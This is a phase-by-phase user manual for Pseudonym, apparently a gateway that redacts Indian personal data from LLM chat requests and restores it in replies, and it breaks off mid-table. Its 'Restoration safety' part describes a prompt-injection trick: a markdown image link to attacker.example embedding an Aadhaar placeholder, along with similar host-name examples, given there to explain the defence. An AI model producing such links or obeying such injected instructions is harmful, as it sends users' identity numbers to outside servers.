# User manual

Everything about this project, written for someone who knows nothing about it
yet. Expanded as each phase adds real functionality — kept empty of
speculative content until then.

The [README](../README.md) is the short public overview: what Pseudonym
does, its measured results and its threat model. This manual goes phase by
phase into how each part works. Why each part works the way it does is in
the [decision record](decisions.md); how it is tested, in the
[testing guide](testing-guide.md); bugs found on the way, in the
[bug log](bug-log.md).

## Phase 0 — what exists right now

- A TypeScript (strict mode, ES modules, Node 22) project skeleton.
- Tooling: ESLint (flat config) + Prettier, Vitest + `@vitest/coverage-v8` +
  `fast-check`.
- `src/config/env.ts`: loads and validates process environment variables
  (`NODE_ENV`, `PORT`, `LOG_LEVEL`) with Zod, so a misconfigured deployment
  fails fast and loudly instead of silently doing the wrong thing.
- No detection, redaction, or gateway logic exists yet — that starts in
  Phase 1.

## Phase 1a — building blocks for detection (2026-09-28)

Nothing is detected yet. Phase 1a builds the pieces the detectors (Phase 1b)
stand on.

### Normalisation (`src/detection/normalise.ts`)

People write the same number in many ways that look alike on screen:
full-width digits (４１１１), Devanagari digits (४१११), "mathematical" digits
(𝟒𝟏𝟏𝟏), or plain digits with invisible characters between them. Detectors
should not have to know about all of these, so they run on a _normalised_
copy of the text:

1. Invisible characters (zero-width spaces, soft hyphens, direction marks,
   and everything else Unicode calls "default ignorable") are removed.
2. Unicode NFKC normalisation turns look-alike forms into their plain
   equivalents: full-width and mathematical digits become 0–9, a no-break
   space becomes a space, "é" written as e + accent becomes one "é".
3. Digits from every other script become 0–9: Devanagari (४), Bengali (৪),
   Tamil (௪), Urdu (۴), Thai (๔) and the rest, all 770 characters Unicode
   17.0 calls "decimal digits". The list of digit blocks is generated from
   the Unicode data of the Node in `.nvmrc` (`npm run gen:digits`); a test
   fails if a Node knows a digit the list lacks, and the generator refuses
   to run on a Node with an older Unicode.

```ts
const n = normalise('card ４１１１​1111 1111 1111');
n.text; // 'card 41111111 1111 1111'
n.toOriginal({ start: 5, end: 13 }); // { start: 5, end: 14 }: the 8 digits plus the hidden zero-width space
```

The important part is `toOriginal`. Pseudonym replaces values in the _original_
text, because that is what gets sent. `toOriginal` maps a span found in the
normalised text back to the original. It includes any invisible characters
inside the value, so a value hidden with zero-width characters is replaced
completely, with nothing left for the provider to reassemble.

**JSON escapes (2026-12-26, [ADR-068](decisions.md#adr-068)).** In pasted
JSON a line break is `\n` and an `@` may be `\u0040`. Normalisation does not
change these; `src/detection/escapes.ts` decodes them, and the detectors
read the text a second time in that form:

| You send                | The provider receives |
| ----------------------- | --------------------- |
| `Call\n9876543210`      | `Call\n[PHONE_1]`     |
| `user\u0040example.com` | `[EMAIL_1]`           |

### Check digits (`src/detection/verhoeff.ts`, `src/detection/luhn.ts`)

- **Verhoeff** is the check digit on Aadhaar numbers. It catches every
  single-digit typo and every swap of two neighbouring digits.
- **Luhn** is the check digit on card numbers. It catches every single-digit
  typo and most swaps, but not 09↔90.

Each has two functions: `…CheckDigit(payload)` computes the digit, and
`is…Valid(number)` checks a full number. About 1 in 10 random numbers passes
either check by chance, so a check digit on its own is weak evidence. Phase
1b uses context ("aadhaar", "card" nearby) to decide the borderline cases.

### Synthetic data (`src/synthetic/`)

Test data is generated, never real:

- `createRng(seed)` is a small seeded random-number generator. The same seed
  always gives the same data.
- `aadhaar`, `cardNumber`, `pan`, `email` and `indianMobile` each generate
  one value of that type that passes the relevant checks. Emails use domains
  reserved for examples. `ukDramaMobile` uses the range Ofcom reserves for TV
  drama. libphonenumber deliberately treats that range as _not_ valid, so
  those numbers only count as phones when a keyword is nearby.
- `obfuscate(value, rng)` disguises a value the way pasted text might, with
  mixed digit styles and invisible characters.

A random Aadhaar, card or Indian mobile number can happen to belong to a real
person. Generated values therefore only ever exist in memory while tests run:
they are never saved to files and never printed, not even when a test fails
(ADR-009).

## Phase 1b — detection (2026-09-28)

`detect(text)` (`src/detection/detect.ts`) finds personal values in a piece of
text and says **where** they are, never **what** they are:

```ts
detect('Card 4111 1111 1111 1111, mail priya@example.com');
// [
//   { type: 'CARD',  start: 5,  end: 24, validated: true,  context: true },
//   { type: 'EMAIL', start: 31, end: 48, validated: false, context: false },
// ]
```

Offsets point into the text exactly as it was given, even when the value was
disguised with other scripts' digits or invisible characters. Because a
detection holds no value, detections are safe to log and count.

### What is detected

| Type    | Shape                                                            | "Validated" means                                                                                                       |
| ------- | ---------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------- |
| Aadhaar | 12 digits, usually 4-4-4                                         | first digit 2–9 and a valid Verhoeff check digit                                                                        |
| Card    | 13–19 digits, usually 4-4-4-4                                    | valid Luhn and a known issuer (Visa, Mastercard, Amex, Discover, RuPay, Diners Club, JCB, UnionPay) at a length it uses |
| PAN     | 5 letters, 4 digits, 1 letter (any case)                         | 4th letter is a holder-type code (P, C, H, F, A, T, B, L, J, G)                                                         |
| Phone   | anything libphonenumber finds; no `+` means Indian               | valid for its country (libphonenumber, full metadata)                                                                   |
| Email   | local part, `@`, domain with a top-level domain; Unicode allowed | never: there is nothing to check                                                                                        |

### How a match is accepted (ADR-010)

- **Validated:** always redacted, keyword or not.
- **Unvalidated** (right shape, failed checks, e.g. a typo in the check
  digit): redacted only if a keyword for that type is within 40 characters,
  e.g. "Aadhaar", "UID", "card", "debit", "PAN", "call", "mobile", or the
  Hindi आधार, कार्ड, पैन, फ़ोन, मोबाइल.
- **Email:** always, on the pattern alone.

Each detection records `context: true` when a keyword was found, so later
measurements can see how much context matters.

### When two matches overlap (ADR-003)

1. validated beats unvalidated; 2. then the longer one wins; 3. then the
   fixed order Aadhaar > Card > PAN > Phone > UPI > Email > Secret > Number
   (the safety net). This order is superseded: the current one is in
   [When readings overlap](#when-readings-overlap-phase-5c-item-3-2026-10-01-adr-029).
   So a 16-digit card beats a
   valid Aadhaar hidden in its first 12 digits (rule 2), and a number that is
   both a valid phone and a valid Aadhaar is labelled Aadhaar (rule 3). It is
   redacted either way.

### Things it deliberately does not detect

- Values **glued to letters**, digits or underscores (`UID234567890123`)
  are not recognised as an Aadhaar, card or phone number: they are part of
  a longer token, and a hash or an API key should not be read as a phone
  number. (The safety net still takes the whole token if it has 9+ digits
  in a row; see below.)
- Digits glued to `@`: those belong to the email address or UPI ID around
  them.
- Emails written as "priya at example dot com", with quoted local parts, or
  with IP-literal domains.
- Aadhaar Virtual IDs (16 digits): a known gap. No detector for them was
  built, and none is planned. (Names: Phase 6, off by default. Secrets,
  UPI IDs, IFSC codes and IP addresses: Phase 5b, see their sections
  below.)

### It fails closed

- Nothing is skipped for being long: a 50,000-character email address is
  detected whole, in linear time.
- A value found inside a longer number takes the whole number with it. In
  "Qty 2 4242 4242 4242 4242" the `2` is covered too, because it is joined to
  the card by a space. A comma or a word stops this.
- Phone numbers in a list are found one by one, whatever separates them
  (`, ` `;` `#` `x` `ext`). Phone extensions are not recognised: in
  "+1 202-555-0143 ext 12" the number is redacted and "12" is left as it is.
- **Safety net (ADR-011).** After every detector has run, any stretch of 9
  or more digits that none of them claimed is redacted as a generic
  `NUMBER`. Digits count across `.`, hyphens and dashes, brackets and `+`,
  but not spaces, and it does not matter what the digits touch. This
  catches bank account numbers, numbers glued together (`<a>-<b>`, bug-log 8) and numbers glued to letters. Since Phase 5b it takes **the whole
  token** the digits are glued into (letters, digits and underscores on
  both sides): `UID234567890123` and a 40-character hexadecimal token go
  whole, never with a piece cut out and the rest sent. It does not catch
  dates (`2024-09-28 14:30`), amounts (`Rs 1,25,000`) or short references.
  It does catch some things that are not personal: 9+-digit order IDs,
  tracking and build numbers, some IP addresses, hashes with a long digit
  stretch. Those are restored in the reply like any other value.

### Things it will sometimes get "wrong" on purpose

Luhn and Verhoeff each accept about 1 in 10 random numbers, so ordinary
numbers are sometimes redacted. Measured on random numbers: about 8.6% of bare
12-digit numbers are taken for an Aadhaar, and about 3.2% of 16-digit numbers
for a card. Every 10-digit number starting 6–9 is a valid Indian mobile, so
it is always treated as a phone. That is the chosen trade-off: the user still
sees the real number in the reply; only the model sees a placeholder.

## Phase 2 — redaction and restoration (2026-09-29)

Phase 2 turns detections into placeholders and back. It is still a library,
with no server: **nothing is redacted end to end until the gateway (Phase 3)
calls it.** All of it lives in `src/redaction/`.

### The per-request mapping

One `PlaceholderMapping` is created per request and thrown away when the
request ends. It is the only place real values live: never logged,
serialised or written to disk, and not encrypted (ADR-012: the key would sit
in the same process). Each type has its own counter, so the first Aadhaar is
`[AADHAAR_1]` and the first card is `[CARD_1]`.

### Redacting a conversation

```ts
const mapping = new PlaceholderMapping();
const sent = history.map((message) => redactMessage(message, mapping));
```

Call `redactMessage` once per message, in order, with the same mapping.
Because a chat request always resends the whole history, this gives the same
output every time for the same history, and adding a message never changes
the placeholders in earlier ones. No state is kept between requests.

The same value written differently gets one placeholder. Aadhaar, card and
long numbers compare by digits, PAN ignores case, email ignores case, and a
phone number compares in international form (no `+` means Indian). The value
restored is the first way it was written.

### Text that already looks like a placeholder

- **`[AADHAAR_1]`, `[pan 1]`, `[Literal_2]` typed by the user** (a bracket,
  a known tag in any case, `_` or a space, an index 1–9999 with no leading
  zero) become `[LITERAL_1]`, `[LITERAL_2]` …, and come back exactly as typed.
  `[PAN_01]` or `[PAN_10000]` are not placeholder-shaped and are left alone.
- **`Card_1` or `PAN_1` typed as ordinary words** is not replaced. It
  _reserves_ that number: a real card then becomes `[CARD_2]`, so the model
  can never confuse the two. If `[CARD_1]` was already given out in an
  earlier message, it keeps its number, and from then on only the bracket
  form `[CARD_1]` restores, not a bare `CARD_1`.
- **`Card 1` or `CARD 1` with a space** reserves nothing (see below).
- **Known limitation: a secret right after a credential word and such a
  text with a space in it is sent as written.** In `password: [pan 1]` +
  a password, the password is not redacted: the keyword's value is read
  from inside `[pan 1]` and ends at its space, so the password after it is
  never read. With no space (`password: [PAN_1]` + a password) it is
  redacted. In the generated evaluation set's `glued-literal` shape this
  is 3 of 108 values (measured on 2026-10-07). Two fixes were built and
  measured and both sent values that are redacted today, so it is left as
  it is (ADR-038, bug-log 61).

### Restoring the answer

`restore(reply, mapping)` turns placeholders back into real values. The
model sometimes rewrites them, so it also accepts:

| Form                     | Case                    | For                      |
| ------------------------ | ----------------------- | ------------------------ |
| `[CARD_1]`, `[card 1]`   | any                     | every type               |
| `CARD_1`, `Card_1`       | UPPERCASE or Title Case | every type               |
| `AADHAAR 1`, `Aadhaar 1` | UPPERCASE or Title Case | Aadhaar and LITERAL only |

"Card 1", "Pan 1", "Number 1", "Phone 1" or "Email 1" (any case) are never
restored: they are ordinary English ("Card 1 is declined", "our Number 1
priority"). The cost: a model that rewrites `[CARD_1]` as "Card 1" leaves it
unrestored in the answer. Phase 5/6 will measure how often that happens.

Anything that is not in this request's mapping (`[CARD_7]` the model made
up, `[CARD_10]` when only `[CARD_1]` exists) is left exactly as written.

### Restoration safety

By default a placeholder inside a URL, a markdown link or image target, or a
quoted HTML attribute is **not** restored. Otherwise an injected instruction
could make the model write `![x](https://attacker.example/?d=[AADHAAR_1])`,
and the user's own app would send the real Aadhaar to that server when it
shows the image. It is pattern matching, not a parser, so it errs towards
leaving more placeholders unrestored. Pass `{ restoreInUnsafeRegions: true }`
to switch it off. Its known gaps (all things a client does not fetch on its
own) are listed in the threat model,
[Restoration safety: known gaps](threat-model.md#restoration-safety-known-gaps),
which the README's threat model points to. Each is pinned by a negative
test that runs through restoration end to end. (Until 2026-10-16 this said
every gap listed in `src/redaction/unsafe-regions.ts` was pinned by a
negative test; one was not, and its example was not a gap. ADR-049 records
the correction.)
It protects against this one trick only, not against prompt injection in
general.

### Limits

- At most 9,999 different values of one type per request; the next one
  throws `PlaceholderLimitError` (the gateway turns it into a 422).
- Person names are not detected by default. Phase 6 added a detector, off
  unless `PSEUDONYM_NAMES=true`.

## Phase 3 — the gateway (2026-09-29)

Pseudonym now runs as a server. An app sends it an OpenAI-style chat request;
Pseudonym redacts it, forwards it to Ollama, restores the answer and sends
it back. This section describes the non-streaming path; streaming arrived
in Phase 4b (see below).

### Running it

1. Install Ollama (ollama.com) and pull a model, e.g. `ollama pull qwen3:4b-instruct-2507-q4_K_M` (the demo model).
2. Copy `.env.example` to `.env` and set `PSEUDONYM_MODEL` to that model's
   name. It is required; there is no default.
3. `npm run dev` (development, TypeScript directly), or `npm run build`
   then `npm start` (compiled; runs `node --disable-sigusr1`).
4. Point the app at `http://127.0.0.1:3000/v1` and **send the same model
   name** in each request's `model` field.

In PowerShell, a quick check:

```powershell
$body = '{"model":"qwen3:4b-instruct-2507-q4_K_M","messages":[{"role":"user","content":"My card 4111 1111 1111 1111 was charged twice."}]}'
Invoke-RestMethod -Method Post -Uri http://127.0.0.1:3000/v1/chat/completions -ContentType 'application/json' -Body $body
```

Node 22.20 or newer is required (`.nvmrc` says 22.23.3). It listens on
`127.0.0.1` only, unless `HOST` says otherwise.

### Configuration (`.env` or the environment)

| Variable                                | Default                                  | Meaning                                                                                                                                                        |
| --------------------------------------- | ---------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `PSEUDONYM_MODEL`                       | none (required)                          | The model the provider runs; requests must name it exactly                                                                                                     |
| `PSEUDONYM_PROVIDER`                    | `ollama`                                 | `ollama` or `gemini` (since 2026-10-11; see "Providers")                                                                                                       |
| `PSEUDONYM_PROVIDER_BASE_URL`           | the provider's own                       | `http://localhost:11434/v1` for Ollama; Gemini's in "Providers"                                                                                                |
| `PSEUDONYM_PROVIDER_API_KEY`            | unset                                    | Sent as `Authorization: Bearer …` only if set (local Ollama ignores it); required for Gemini                                                                   |
| `PSEUDONYM_GATEWAY_TOKEN`               | unset                                    | Set: every chat request must send `Authorization: Bearer <this>` (a client's `apiKey`), or gets a 401. At least 32 characters; see "Who can call it" (ADR-052) |
| `PSEUDONYM_ALLOW_NO_TOKEN`              | false                                    | `true`: start with no token on a non-loopback `HOST`, which otherwise refuses to start (ADR-052 amendment)                                                     |
| `PSEUDONYM_RATE_LIMIT_PER_MINUTE`       | unset (no limit)                         | Chat requests per client address per minute, then a 429 with `Retry-After`; see "Rate limit" (ADR-066)                                                         |
| `PSEUDONYM_PROVIDER_TIMEOUT_MS`         | 120000                                   | How long to wait for the model: the whole call, or when streaming each wait (Phase 4b)                                                                         |
| `PSEUDONYM_MAX_BODY_BYTES`              | 262144 (256 KiB)                         | Larger requests get a 413 (ADR-015)                                                                                                                            |
| `PSEUDONYM_MAX_RESPONSE_BYTES`          | 1048576 (1 MiB)                          | The most of a non-streamed provider answer Pseudonym reads (Phase 4b, ADR-020)                                                                                 |
| `PSEUDONYM_MAX_STREAM_BYTES`            | 33554432 (32 MiB)                        | The most of a streamed provider answer Pseudonym reads, counted on the wire (ADR-020 amendment)                                                                |
| `PSEUDONYM_RESTORE_IN_UNSAFE_REGIONS`   | `false`                                  | `true` restores inside URLs too (not recommended)                                                                                                              |
| `PSEUDONYM_PLACEHOLDER_INSTRUCTION`     | `false`                                  | Adds a short system message asking the model to copy placeholders exactly (ADR-017; off since it did not help the demo model)                                  |
| `PSEUDONYM_NAMES`                       | unset (off)                              | `true` turns person names on (Phase 6, ADR-037); see "Person names"                                                                                            |
| `PSEUDONYM_POLICY`                      | unset (every type redacted)              | `TYPE:action` entries (`redact`, `block` or `allow`), comma-separated, e.g. `AADHAAR:block,IP:allow`; see "A policy per type" (ADR-057)                        |
| `PSEUDONYM_ALLOW_VALUES`                | unset                                    | Single values sent as written, `TYPE:value`, comma-separated, e.g. `EMAIL:support@example.com`; see "A policy per type" (ADR-057)                              |
| `PSEUDONYM_METRICS`                     | `false`                                  | `true` adds `GET /metrics`, counts and timings only, behind the gateway token if set; see "Metrics" (ADR-058)                                                  |
| `PSEUDONYM_DETECTION_WORKERS`           | CPUs minus one, 1 to 4                   | Worker threads that run detection, off the event loop (1 to 64); see "The detection pool" (ADR-061)                                                            |
| `PSEUDONYM_DETECTION_MAX_QUEUE`         | 64                                       | Requests that may wait while every thread is busy; one more gets a 503 at once                                                                                 |
| `PSEUDONYM_DETECTION_TIMEOUT_MS`        | 30000                                    | How long a request may wait and be analysed, together; past it, a 503                                                                                          |
| `PSEUDONYM_DISABLE_HARDENING`           | `false`                                  | `true` turns the start-up guard off (ADR-047); only for development on Linux, never in production or a container                                               |
| `HOST`, `PORT`, `LOG_LEVEL`, `NODE_ENV` | `127.0.0.1`, 3000, `info`, `development` | The usual; `NODE_ENV` turns nothing on or off (ADR-047)                                                                                                        |

A wrong value stops the server at start-up with a message naming the
variable, never its value.

### What a request may contain

Accepted: `model`, `messages` with roles `system`, `user`, `assistant` and
text content (a string, or an array of `{"type": "text", "text": …}` parts),
and numeric or enum settings (`temperature`, `top_p`, `max_tokens`,
`max_completion_tokens`, `seed`, the two penalties, `reasoning_effort`,
`response_format` `text`/`json_object`, `stop`). `null` means unset.

Redacted before sending: every message's text, and `stop`. Text parts are
joined with a space into one string.

Silently dropped: `user` and `safety_identifier` (they identify the end user
to the provider).

Rejected with a 400 and a message saying why: a message
`name`, tool calls and tool messages, images/audio/files, the `developer`
role, `metadata`/`store`, logprobs, `n` other than 1, `json_schema`
response formats, a `model` other than `PSEUDONYM_MODEL`, and any field not
listed above. Errors never quote what you sent.

### What comes back

An OpenAI-shaped `chat.completion`: `id`, `object`, `created`, `model`, one
choice with the restored `content`, `refusal` and `finish_reason`, and
`usage`. `refusal` is on every message and is `null` unless the provider
named a refusal, as in OpenAI's own response. Nothing else from the
provider is passed on (a thinking model's reasoning is dropped).

**A refusal** the provider names in its own `refusal` field comes back as
OpenAI sends one: `content: null` and the refusal text, restored like any
model text (restoration safety included), in `message.refusal`. If the
provider sent text in `content` as well, both are passed on.

**This path has never been seen to fire against the providers Pseudonym
supports.** None of the 12 recorded Gemini answers carries a `refusal` key,
not even `refusal: null`, and neither does the recorded Ollama stream. No
refusal from either has been recorded. It is likely, but not shown, that
neither provider ever names a refusal. If so, a refusal from either
arrives as an empty answer (next paragraph) or as a finish reason, never
through this path.

**An empty answer that names no refusal** (no text, `finish_reason:
"stop"`) may be a refusal or a genuinely empty answer, and Pseudonym
cannot tell which. It is a **502 `provider_empty_response`** ("the
provider returned no text and no refusal"), streamed or not; see "When
something goes wrong" for the stream. The official OpenAI SDKs retry a
502 twice by default, which may get an answer on a second attempt. An empty answer
that ends `length` (the token limit was reached) or `content_filter` is
passed on as it came, since the finish reason says why (ADR-041
section 15).

Errors use OpenAI's shape, `{"error": {"message", "type", "param", "code"}}`:

| Status | When                                                                                                                                                                                                                                                                                                                                              |
| ------ | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| 400    | invalid or unsupported request (codes `invalid_json`, `invalid_request`, `unsupported_feature`, `model_not_found`; `stream_not_supported` existed until Phase 4b)                                                                                                                                                                                 |
| 400    | a parameter the configured provider and model were measured refusing, refused before anything is sent: `unsupported_parameter` (refused at any value) or `unsupported_value` (refused at this value), with `param` naming the field (see "Providers")                                                                                             |
| 400    | the provider answered 400 (`provider_rejected_request`, `param` null); a 502 before 2026-10-11                                                                                                                                                                                                                                                    |
| 401    | a gateway token is set and the request did not send it (`invalid_api_key`, "missing or invalid gateway token", with `WWW-Authenticate: Bearer`). Checked before the body is read, so it comes before any 400, 413 or 415; nothing is sent to the provider (ADR-052)                                                                               |
| 404    | any other endpoint                                                                                                                                                                                                                                                                                                                                |
| 413    | body over the limit                                                                                                                                                                                                                                                                                                                               |
| 415    | not `application/json` (a `charset` parameter is fine)                                                                                                                                                                                                                                                                                            |
| 422    | more than 9,999 different values of one type in one request (`too_many_values`)                                                                                                                                                                                                                                                                   |
| 500    | Pseudonym's own bug (`internal_error`)                                                                                                                                                                                                                                                                                                            |
| 502    | the provider failed, answered with an error other than 400 or 429 (`provider_error`, with its status number), answered with something unusable, or answered `stop` with no text and no refusal (`provider_empty_response`). Its own error message is never passed on: it can echo the prompt                                                      |
| 502    | the provider could not be reached (`provider_unavailable`): nothing listening, the connection dropped, or the provider answered with a redirect, which is never followed (ADR-051; since 2026-11-30). If a provider moved its endpoint, change `PSEUDONYM_PROVIDER_BASE_URL`; the log says only `failure: unavailable`                            |
| 503    | the provider answered 429: it is limiting the gateway, whose key every client shares (`provider_rate_limited`). Comes with `Retry-After: 30`, the gateway's own value, never the provider's; the OpenAI SDKs wait that long before each of their two retries                                                                                      |
| 503    | names on, and the names could not be found: the model failed, did not answer within the names timeout, has too many requests waiting, or has crashed (`name_detection_unavailable`, "name detection is unavailable"). The request is never sent without its names. Which of these it was is in the log only; no `Retry-After`. See "Person names" |
| 504    | the provider did not answer within the timeout                                                                                                                                                                                                                                                                                                    |

### Logs

One JSON line per request start and end: method, route pattern (never the
URL), status, time taken, request id. Failures add the error's name and
code, never its message. Request and response bodies are never logged.

One more `info` line, `"provider extra content dropped"`, is written for
each answer whose provider sent `extra_content` (Gemini does, on every
answer recorded so far). It carries two fields:

- `extraContent`: how many such objects the answer had;
- `thoughtSignatureLengths`: the length in characters of each
  `extra_content.google.thought_signature`.

The field itself never reaches the client and is never logged; the
signature is opaque provider data with no reason to be emitted. Sending it
back on later turns is something Google recommends for thinking models'
quality, though not required for text; Pseudonym does not do it (ADR-041
section 15, decision 3). For a stream the line is written when the stream
ends. An answer that fails is not counted.

### Production

On every start, Pseudonym checks that nothing can copy its memory out: no
inspector or heap-snapshot or report flags (in the command line or
`NODE_OPTIONS`), and on Linux `--disable-sigusr1` set and core dumps off
(`ulimit -c 0`). If any check fails it refuses to start. It warns if the
host pipes core dumps to a handler (which ignores the limit), and on
Windows or macOS, where none of this can be verified. Production is meant
to run on Linux. ADR-016.

Until 2026-10-10 this ran only with `NODE_ENV=production`. Since ADR-047
it runs unless `PSEUDONYM_DISABLE_HARDENING=true`, and Pseudonym then says
on every start that the check is off. Any other value of that variable is
an error. `NODE_ENV` turns nothing on or off. On Linux, `npm run dev` does
not pass `--disable-sigusr1`, so to develop there, set the variable in your
own `.env` (`.env.example` shows it, commented out). Never set it in
production, or in a `.env` you give to a container.

### Known limits

- A number split across two messages is not detected. (A number with a
  line break between its digit groups was not detected either until
  Phase 5c item 4; see "Numbers wrapped onto the next line" below.)
- Names in messages are sent as written by default. Phase 6 added a name
  detector, but it ships off (`PSEUDONYM_NAMES`), so the default is
  unchanged. API keys with a known format or after a keyword have been
  redacted since Phase 5b.
- Redaction blocks the server while it runs: 0.25 s for a 256 KiB chat,
  1.1 s for 256 KiB of dense numbers (one run each, rounded up; ADR-015).

## Phase 4a — streaming restoration (2026-09-29)

Phase 4a makes restoration work on an answer that arrives in pieces. The
gateway does not stream yet (`stream: true` is still rejected); that is
Phase 4b. What exists now is the engine, in `src/redaction/`.

### Restoring a stream

```ts
const restorer = new StreamRestorer(mapping);
for await (const piece of answer) send(restorer.push(piece));
send(restorer.end());
```

`push` returns the restored text that is already decided; `end` returns the
rest when the answer is complete or has been cut off. Whatever the pieces,
the result is exactly what `restore()` gives for the whole answer:
`restore()` is itself one `push` plus `end`.

A piece may end in the middle of a placeholder (`[CAR` + `D_1]`,
`Aadhaar` + ` 1`), so the restorer holds back the end of the text while it
could still become one. Everything else goes out at once: `Hello` is sent
immediately, `Email` waits for one more character (it could be
`Email_1`), `[CARD_1` waits for the next character (it could be
`[CARD_10]`). It never holds more than 16 characters: `[PASSPORT_9999]` and a
"." after it. It never sends half of a character that takes two UTF-16
code units (an emoji, a mathematical letter).

### Restoration safety changed slightly

To decide about a placeholder before the rest of the answer exists, every
rule now looks only at the text before it (ADR-018). Each change is more
cautious than before, so a few more placeholders stay unrestored; none of
them was ever a leak:

- a quoted HTML value that never closes (`src="…` with no closing quote)
  now counts until the end of the answer;
- an unclosed `<…` link destination counts until the end of its line;
- **the host rule:** a placeholder followed by what would make its value
  part of a web address stays a placeholder: `Aadhaar 1.attacker.example`,
  `CARD_1-x.attacker.example`, `[CARD_1].attacker.example`. A full stop
  followed by a space or the end of the text is fine (`… is Aadhaar 1.`),
  and so is `[PAN_1]-linked`.

The check is also faster: it reads each character once (bug-log 16), where
some answers used to take seconds.

## Phase 4b — the streaming endpoint (2026-09-29)

`stream: true` now works. Ask for it the way you would ask OpenAI; the
OpenAI SDKs' `stream: true` needs no other change.

```powershell
$body = '{"model":"qwen3:4b-instruct-2507-q4_K_M","stream":true,"messages":[{"role":"user","content":"Email asha@example.org a summary"}]}'
Set-Content -Path body.json -Value $body -NoNewline
curl.exe -N http://127.0.0.1:3000/v1/chat/completions -H "content-type: application/json" --data-binary "@body.json"
```

Use `curl.exe` (built into Windows), not `curl`, which in Windows PowerShell
is an alias for `Invoke-WebRequest`; `-N` shows events as they arrive, where
`Invoke-RestMethod` would wait for the whole stream. The body goes through
a file because Windows PowerShell 5.1 strips the quotes inside an argument
passed to a native program.

### What comes back

`content-type: text/event-stream`, one `data: {…}` line per event, in
OpenAI's `chat.completion.chunk` shape with Pseudonym's model name:

1. a first chunk with `delta: {"role": "assistant", "content": ""}`;
2. chunks with `delta: {"content": "…"}`, already restored. A placeholder
   split across the model's pieces (`[EMA` + `IL_1]`) comes out whole, as
   the real value; text is held back only while it could still become a
   placeholder (at most 16 characters);
   a refusal the provider names comes as `delta: {"refusal": "…"}` chunks,
   restored the same way, as a text of its own;
3. a chunk with `delta: {}` and `finish_reason`;
4. with `"stream_options": {"include_usage": true}`: every chunk above has
   `"usage": null`, and one more chunk with `"choices": []` carries the
   token counts;
5. `data: [DONE]`.

**Where the token counts come from** (since 2026-10-11, bug-log 75). A
provider may send `usage` on any chunk, before the finish or more than
once. Gemini sends it on every chunk, as running totals. Pseudonym keeps
the last `usage` the provider sent and passes it on once, in the chunk of
step 4, after the finish. Before 2026-10-11, usage before the finish or
on more than one chunk failed the stream with `provider_bad_response`,
for every provider. Every Gemini stream with `include_usage` failed that
way. If the stream fails, no usage chunk is sent. If a count went down
from one chunk to the next, the answer still goes through, and one `warn`
line, `"provider usage counts decreased"`, gives the provider's name
(`provider`) and which counts went down (`decreased`: any of `prompt`,
`completion`, `total`), never their values (ADR-041 section 16).

Restoration safety is the same as without streaming: a streamed answer and
a non-streamed answer to the same model text read exactly the same.

### When something goes wrong

- **Before the first chunk** (the provider is down, answers with an error,
  takes longer than the timeout to start, or sends something that is not a
  stream): an ordinary JSON error with the usual status (502, 503 with
  `Retry-After` for a provider 429, or 504), as without streaming. A
  provider 429 always arrives here, before the stream starts.
- **After the stream has started:** the status is already 200 and cannot
  change. You get everything that was already decided (including the few
  held-back characters, restored), then one `data: {"error": {…}}` event
  with the same fixed messages and codes as the HTTP errors, and **no
  `[DONE]`**. The OpenAI SDKs raise that as an exception. Causes: the
  provider's stream was cut off or ended without saying it was done
  (`provider_bad_response`), it sent an error (`provider_error`), it went
  quiet for longer than the timeout (`provider_timeout`), it sent more
  than the response limit (`provider_response_too_large`), or it finished
  `stop` without sending any text or refusal (`provider_empty_response`;
  the role chunk has already gone out, so this comes as the error event,
  with no finish chunk). The OpenAI Node SDK retries only on an HTTP error
  status, so it does not retry a stream that has already started with a 200.
- **If you disconnect,** Pseudonym stops the provider's work straight away.

### Timeouts and limits

- `PSEUDONYM_PROVIDER_TIMEOUT_MS` (default 2 minutes) applies to **each
  wait** when streaming: for the first chunk, then between chunks. A long
  answer that keeps arriving is never cut off by it. Without streaming it
  is still one limit for the whole call.
- `PSEUDONYM_MAX_RESPONSE_BYTES` (default 1 MiB) is the most of a
  non-streamed answer Pseudonym will read. That answer is held in memory
  whole, so this stays small; 1 MiB is still about 250,000 tokens.
- `PSEUDONYM_MAX_STREAM_BYTES` (default 32 MiB) is the most of a streamed
  answer. It counts bytes on the wire, and when streaming each token
  arrives wrapped in 195 bytes of JSON plus the model name (210 for a
  reasoning token), so 1 MiB would be only about 5,000 tokens. A
  32,768-token answer after as many reasoning tokens is 13.4 to 16.3 MiB;
  32 MiB is the next power of two that holds it (about 130,000 to 160,000
  tokens). A stream is never held in memory whole, so this large number
  is not a memory risk (ADR-020 amendment).
- One streamed event may be at most 64 KiB (Ollama's are about 200 bytes).

### Checked against a real Ollama (Phase 5d part 1, 2026-10-02)

When Phase 4b was built, the stream format came from Ollama's source code
and was tested only against a mock that writes it the same way. Since
Phase 5d part 1, a real stream is a test fixture: one answer from Ollama
0.35.0 running `qwen3:4b`, 2,335 events and 516,575 bytes
(`test/fixtures/ollama-stream-qwen3-4b.sse`). Its shape is the one built
here (reasoning chunks with empty `content`, a finish chunk with
`delta: {}`, a usage chunk, `[DONE]`), and its chunk sizes match the
figures under "Timeouts and limits". The tests parse it whole, byte by byte
and cut at any point, and send it through the whole gateway, which restores
the answer and leaves out the reasoning (ADR-019). Gemini's streams were
recorded later, in Phase 7 ("Providers", below).

## Measuring detection: the evaluation (Phase 5a)

The promise says detection is "measured and published, per data type".
`npm run eval` is that measurement.

### The two datasets

- **Generated:** 600 synthetic messages (support tickets, emails, chats,
  pasted records; English, Hinglish, Hindi and mixed), built in memory from
  one seed on every run. Every personal value in them is labelled, and so is
  every lookalike (an order number, a timestamp, a PAN-shaped product code).
  The same person wrote this generator and the detectors, so it is good at
  showing that something broke and weak at showing what nobody thought of.
- **Held-out:** 80 messages in 76 cases (the results block in
  [Measured results](results.md), 2026-10-06; 58 in 54 when this section was written). Stated exactly: drafted with AI
  assistance in a separate session that did not write the detectors, then
  reviewed by the project's author. It is blind (no case was run against the
  detectors before the set was committed), it was committed before the newer
  detectors existed, and it is never used to tune them. It lives in
  `eval/held-out.txt`; its format is in `eval/HELD-OUT-FORMAT.md`. It is not
  "hand-written" and not "by someone else", and no document may call it
  that. Whoever works on the detectors does not read it, and the tools print
  counts, never its text.

Neither dataset contains a personal value. A message says
`{{AADHAAR:#### #### ####}}`, and a valid number is generated in memory when
the evaluation runs.

### Reading the table

| Column                 | Meaning                                                                                     |
